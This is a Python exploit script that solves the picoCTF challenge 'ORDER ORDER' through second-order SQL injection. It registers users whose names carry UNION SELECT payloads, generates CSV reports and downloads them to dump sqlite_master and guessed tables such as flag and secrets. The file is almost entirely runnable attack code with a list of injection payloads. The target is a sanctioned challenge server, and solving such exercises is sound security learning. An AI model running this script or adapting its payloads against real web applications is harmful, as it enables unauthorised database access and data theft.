#!/usr/bin/env python3
"""
solve_order_order.py - Second-Order SQL Injection Exploit
Target: http://crystal-peak.picoctf.net:51020/
Challenge: ORDER ORDER (picoCTF)

The vulnerability is a second-order SQL injection. A malicious username is stored during
registration, then retrieved unsafely during report generation, where it's used in a SQL
query (likely an INSERT or SELECT with the username). By injecting UNION SELECT, we can
exfiltrate database contents through the generated CSV report.
"""

import requests
import re
import time
import sys

BASE_URL = "http://crystal-peak.picoctf.net:51020"

def random_suffix():
    import random
    return ''.join(random.choices('abcdefghijklmnopqrstuvwxyz0123456789', k=8))

def signup(session, username, email, password):
    """Register a new user account."""
    data = {
        "username": username,
        "email": email,
        "password": password
    }
    r = session.post(f"{BASE_URL}/signup", data=data, allow_redirects=True)
    if r.status_code == 200 and "Sign Up" in r.text:
        # Check if signup succeeded - we may already exist
        if "already" in r.text.lower() or "error" in r.text.lower():
            return False
    return True

def login(session, username, password):
    """Login and return True if successful."""
    data = {
        "username": username,
        "password": password
    }
    r = session.post(f"{BASE_URL}/login", data=data, allow_redirects=True)
    return "Login successful" in r.text or "Dashboard" in r.text or "Expenses" in r.text

def generate_report(session):
    """Request report generation."""
    r = session.post(f"{BASE_URL}/generate_report", data={}, allow_redirects=True)
    return r.status_code >= 200 and r.status_code < 400

def get_reports(session):
    """Get list of report IDs from inbox."""
    r = session.get(f"{BASE_URL}/inbox")
    # Find download links
    report_ids = re.findall(r'/download_report/(\d+)', r.text)
    return report_ids

def download_report(session, report_id):
    """Download a specific report and return its content."""
    r = session.get(f"{BASE_URL}/download_report/{report_id}")
    return r.text

def run_injection(injection_username, password="password123"):
    """
    Perform second-order SQL injection:
    1. Register with malicious username
    2. Login
    3. Generate report
    4. Download and return report data
    """
    session = requests.Session()
    suffix = random_suffix()
    username = injection_username
    email = f"user{suffix}@test.com"
    
    # Try to register
    signup(session, username, email, password)
    
    # Login
    if not login(session, username, password):
        print(f"[-] Login failed for username: {username}")
        return None
    
    print(f"[+] Logged in as: {username}")
    
    # Generate report
    generate_report(session)
    print("[+] Report generation requested, waiting 12 seconds...")
    time.sleep(12)
    
    # Get report IDs
    report_ids = get_reports(session)
    print(f"[+] Found {len(report_ids)} report(s): {report_ids}")
    
    if not report_ids:
        # Try again with longer wait
        print("[!] No reports found, trying again...")
        generate_report(session)
        time.sleep(15)
        report_ids = get_reports(session)
        print(f"[+] Found {len(report_ids)} report(s): {report_ids}")
    
    data = ""
    for rid in report_ids:
        content = download_report(session, rid)
        data += f"\n--- Report {rid} ---\n{content}"
    
    return data


def main():
    print("=" * 60)
    print("ORDER ORDER - Second-Order SQL Injection Exploit")
    print("=" * 60)
    
    # Step 1: Enumerate tables using UNION SELECT from sqlite_master
    print("\n[Step 1] Enumerating database tables...")
    payload = "' UNION SELECT name, NULL, NULL FROM sqlite_master WHERE type='table'--"
    result = run_injection(payload)
    
    if result:
        print(f"[+] Injection result:\n{result}")
        
        # Look for table names in the CSV
        tables = []
        for line in result.split('\n'):
            line = line.strip()
            if line and not line.startswith('---') and not line.startswith('description'):
                # CSV lines that are not the header
                tables.append(line)
        
        print(f"[+] Found potential data: {tables}")
    else:
        print("[-] Step 1 failed!")
        sys.exit(1)
    
    # Step 2: Try to find a hidden/suspicious table
    # Look for table names in the result
    print("\n[Step 2] Looking for hidden tables...")
    
    # Try common table names
    for table_name in ["flag", "flags", "secret", "secrets", "hidden", "admin"]:
        payload = f"' UNION SELECT *, NULL FROM {table_name}--"
        result = run_injection(payload)
        if result:
            print(f"[+] Table '{table_name}' result:\n{result}")
    
    print("\n[Step 3] Also try to get column names from detected tables...")
    # If we found any tables from step 1, enumerate their columns
    # But let's also try to get the flag directly
    
    # Alternative: try to dump the flag directly
    print("\n[Alternative] Trying different extraction methods...")
    
    # Try getting flag from various table/column names
    for try_payload in [
        "' UNION SELECT flag, NULL, NULL FROM flags--",
        "' UNION SELECT flag, NULL, NULL FROM flag--",  
        "' UNION SELECT secret, NULL, NULL FROM secrets--",
        "' UNION SELECT value, NULL, NULL FROM flag--",
        "' UNION SELECT *, NULL, NULL FROM sqlite_master--",
    ]:
        result = run_injection(try_payload)
        if result and "picoCTF" in result or "flag" in result.lower() or "MPTC" in result:
            print(f"[!] FOUND FLAG! Payload: {try_payload}")
            print(f"[!] Result: {result}")
            break


if __name__ == "__main__":
    main()
